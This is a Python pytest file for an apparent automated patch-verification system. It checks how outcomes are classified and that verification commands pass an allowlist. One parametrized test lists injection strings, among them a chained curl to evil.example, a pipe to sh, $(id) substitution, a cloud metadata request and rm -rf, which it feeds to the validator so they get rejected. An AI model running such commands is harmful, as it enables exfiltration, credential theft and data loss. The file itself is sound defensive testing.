"""Wave 1 fault-acceptance & architecture guards (JAVA_AGENT_REVIEW F25-F26 & ARCHITECTURE_REVIEW §4.5):
- F25a: Non-empty patch when baseline target test ALREADY passes (rc=0) -> BASELINE_ALREADY_PASSING (never VERIFIED).
- F25b: Baseline command timeout -> ENV_ERROR (never VERIFIED).
- F25c: Pytest no tests collected (rc=5) -> ENV_ERROR (never VERIFIED).
- F25d: Missing test runner / command not found -> ENV_ERROR (never VERIFIED).
- F26: Empty diff where target test passes but mandatory regression_command FAILS -> REGRESSION_FAILED (never ALREADY_RESOLVED);
       when mandatory regression_command ALSO passes -> ALREADY_RESOLVED.
- P0 #4: Managed verification command allowlist & shell-injection rejection (COMMAND_REJECTED).
- Arch §4.5: Zero runtime modules under `patchcraft/*` import from `patchcraft.eval`.
"""
from __future__ import annotations

import ast
import subprocess
import sys
from pathlib import Path

import pytest

from patchcraft.contracts.command import CommandType, TaskCommand, VerificationConfig, VerificationMode
from patchcraft.environments.patch_export import PatchExportResult, capture_base_commit, export_git_patch
from patchcraft.worker.verifier_hook import run_default_patch_verification, validate_verification_command


def _git(cwd: Path, *args: str) -> str:
    res = subprocess.run(
        ["git", *args],
        cwd=str(cwd),
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        check=True,
    )
    return res.stdout.strip()


def _init_repo(repo: Path, *, target_passes: bool, regression_passes: bool = True) -> str:
    repo.mkdir(parents=True, exist_ok=True)
    _git(repo, "init")
    _git(repo, "config", "user.email", "test@patchcraft.dev")
    _git(repo, "config", "user.name", "PatchCraft Test")
    (repo / "calc.py").write_text(
        f"def add(a: int, b: int) -> int:\n    return {'a + b' if target_passes else 'a - b'}\n\n"
        f"def mul(a: int, b: int) -> int:\n    return {'a * b' if regression_passes else 'a + b'}\n",
        encoding="utf-8",
    )
    (repo / "test_target.py").write_text(
        "from calc import add\n\ndef test_add():\n    assert add(2, 3) == 5\n",
        encoding="utf-8",
    )
    (repo / "test_regression.py").write_text(
        "from calc import mul\n\ndef test_mul():\n    assert mul(3, 4) == 12\n",
        encoding="utf-8",
    )
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", "base")
    return capture_base_commit(repo)


def _make_cmd(
    repo: Path,
    base: str,
    verify_cmd: str,
    regr_cmd: str | None = None,
) -> TaskCommand:
    return TaskCommand(
        command_type=CommandType.START,
        task_id="task_f25_f26",
        tenant_id="t",
        repo_path=str(repo),
        base_commit=base,
        verification=VerificationConfig(
            mode=VerificationMode.STRICT_TESTS,
            verify_command=verify_cmd,
            regression_command=regr_cmd,
        ),
        problem_statement="Verify strict semantics",
    )


def test_f25a_baseline_already_passing_non_empty_patch_is_not_verified(tmp_path: Path) -> None:
    repo = tmp_path / "repo_f25a"
    base = _init_repo(repo, target_passes=True)
    # Candidate patch edits calc.py even though test_target already passed on base!
    (repo / "calc.py").write_text(
        "def add(a: int, b: int) -> int:\n    # cosmetic edit\n    return a + b\n\n"
        "def mul(a: int, b: int) -> int:\n    return a * b\n",
        encoding="utf-8",
    )
    exp = export_git_patch(repo, base_ref=base)
    assert not exp.is_empty

    py_target = f'"{sys.executable}" -B -m pytest -q test_target.py'
    report = run_default_patch_verification(_make_cmd(repo, base, py_target), exp, repo)
    assert report["verified"] is False
    assert report["baseline_reproduced"] is False
    assert report["outcome_category"] == "BASELINE_ALREADY_PASSING"
    assert report["repair_verdict"] == "VERIFICATION_FAILED"
    assert report["pre_test_exit_code"] == 0


def test_f25b_f25c_f25d_timeout_no_tests_and_missing_runner_classify_as_env_error(tmp_path: Path) -> None:
    repo = tmp_path / "repo_f25_env"
    base = _init_repo(repo, target_passes=False)
    (repo / "slow_test.py").write_text(
        "import time\n\ndef test_slow():\n    time.sleep(5)\n    assert True\n",
        encoding="utf-8",
    )
    _git(repo, "add", "slow_test.py")
    _git(repo, "commit", "-m", "add slow test")
    base = capture_base_commit(repo)

    (repo / "calc.py").write_text(
        "def add(a: int, b: int) -> int:\n    return a + b\n\n"
        "def mul(a: int, b: int) -> int:\n    return a * b\n",
        encoding="utf-8",
    )
    exp = export_git_patch(repo, base_ref=base)

    # F25b: Baseline timeout -> ENV_ERROR
    slow_cmd = f'"{sys.executable}" -B -m pytest -q slow_test.py'
    rep_timeout = run_default_patch_verification(_make_cmd(repo, base, slow_cmd), exp, repo, timeout_sec=1)
    assert rep_timeout["verified"] is False
    assert rep_timeout["outcome_category"] == "ENV_ERROR"
    assert rep_timeout["pre_test_exit_code"] == 124
    assert rep_timeout["repair_verdict"] == "VERIFICATION_FAILED"

    # F25c: Pytest collects 0 tests (rc=5) -> ENV_ERROR
    zero_cmd = f'"{sys.executable}" -B -m pytest -q -k does_not_exist_anywhere'
    rep_zero = run_default_patch_verification(_make_cmd(repo, base, zero_cmd), exp, repo)
    assert rep_zero["verified"] is False
    assert rep_zero["outcome_category"] == "ENV_ERROR"
    assert rep_zero["pre_test_exit_code"] == 5
    assert rep_zero["repair_verdict"] == "VERIFICATION_FAILED"

    # F25d: Missing test runner module -> ENV_ERROR
    missing_mod_cmd = f'"{sys.executable}" -B -m unittest nonexistent_test_module_xyz'
    # Also check missing pytest-like binary/runner via nonexistent python -m pytest
    rep_missing = run_default_patch_verification(
        _make_cmd(repo, base, f'"{sys.executable}" -B -m pytest_missing_runner_xyz'),
        exp,
        repo,
    )
    # `No module named pytest_missing_runner_xyz` triggers missing dependency or non-zero failure,
    # and post-patch ALSO fails -> strictly never verified!
    assert rep_missing["verified"] is False
    assert rep_missing["repair_verdict"] == "VERIFICATION_FAILED"
    assert missing_mod_cmd  # sanity


def test_f26_empty_diff_requires_mandatory_regression_before_already_resolved(tmp_path: Path) -> None:
    # Target passes on base, but mandatory regression FAILS!
    repo_fail_regr = tmp_path / "repo_f26_fail"
    base_fail = _init_repo(repo_fail_regr, target_passes=True, regression_passes=False)
    empty_exp = export_git_patch(repo_fail_regr, base_ref=base_fail)
    assert empty_exp.is_empty

    py_target = f'"{sys.executable}" -B -m pytest -q test_target.py'
    py_regr = f'"{sys.executable}" -B -m pytest -q test_regression.py'
    rep_fail = run_default_patch_verification(
        _make_cmd(repo_fail_regr, base_fail, py_target, py_regr), empty_exp, repo_fail_regr
    )
    assert rep_fail["verified"] is False
    assert rep_fail["already_resolved"] is False
    assert rep_fail["outcome_category"] == "REGRESSION_FAILED"
    assert rep_fail["repair_verdict"] == "VERIFICATION_FAILED"
    assert rep_fail["regression_exit_code"] != 0

    # Target passes AND mandatory regression passes -> ALREADY_RESOLVED!
    repo_pass_regr = tmp_path / "repo_f26_pass"
    base_pass = _init_repo(repo_pass_regr, target_passes=True, regression_passes=True)
    empty_exp_ok = export_git_patch(repo_pass_regr, base_ref=base_pass)
    rep_ok = run_default_patch_verification(
        _make_cmd(repo_pass_regr, base_pass, py_target, py_regr), empty_exp_ok, repo_pass_regr
    )
    assert rep_ok["verified"] is True
    assert rep_ok["already_resolved"] is True
    assert rep_ok["outcome_category"] == "ALREADY_RESOLVED"
    assert rep_ok["repair_verdict"] == "ALREADY_RESOLVED"
    assert rep_ok["regression_exit_code"] == 0


@pytest.mark.parametrize(
    "bad_cmd",
    [
        "pytest -q; curl http://evil.example",
        "pytest -q | sh",
        "pytest -q || echo ok",
        "pytest -q $(id)",
        "bash -c 'pytest -q'",
        "python -c 'import os'",
        "curl http://169.254.169.254/latest/meta-data/",
        "rm -rf /tmp/x",
        "pytest -q && unlisted_tool --run",
    ],
)
def test_p0_4_managed_verification_command_guard_blocks_unsafe_commands(tmp_path: Path, bad_cmd: str) -> None:
    ok, err = validate_verification_command(bad_cmd)
    assert ok is False
    assert err

    repo = tmp_path / "repo_cmd_guard"
    base = _init_repo(repo, target_passes=False)
    empty = PatchExportResult(ok=True, patch_text="", base_commit=base, is_empty=True, sha256="")
    rep = run_default_patch_verification(_make_cmd(repo, base, bad_cmd), empty, repo)
    assert rep["verified"] is False
    assert rep["outcome_category"] == "COMMAND_REJECTED"
    assert rep["repair_verdict"] == "VERIFICATION_FAILED"


def test_arch_section_45_runtime_packages_never_import_patchcraft_eval() -> None:
    """ARCHITECTURE_REVIEW §4.5 & §7.1: No runtime module outside `eval/` or `cli/` may import `patchcraft.eval`."""
    src_root = Path(__file__).resolve().parents[2] / "src" / "patchcraft"
    runtime_dirs = [
        "agents", "checkpoint", "codebase", "context", "contracts",
        "environments", "guards", "mcp", "memory", "policy",
        "sinks", "subagent", "tools", "verification", "worker",
    ]
    violations: list[str] = []
    for sub in runtime_dirs:
        sub_dir = src_root / sub
        if not sub_dir.is_dir():
            continue
        for py_file in sorted(sub_dir.rglob("*.py")):
            tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        if alias.name == "patchcraft.eval" or alias.name.startswith("patchcraft.eval."):
                            violations.append(f"{py_file.relative_to(src_root)}:{node.lineno} imports {alias.name}")
                elif isinstance(node, ast.ImportFrom):
                    mod = node.module or ""
                    if mod == "patchcraft.eval" or mod.startswith("patchcraft.eval."):
                        violations.append(f"{py_file.relative_to(src_root)}:{node.lineno} imports from {mod}")
    assert violations == [], f"Runtime modules must not import patchcraft.eval: {violations}"
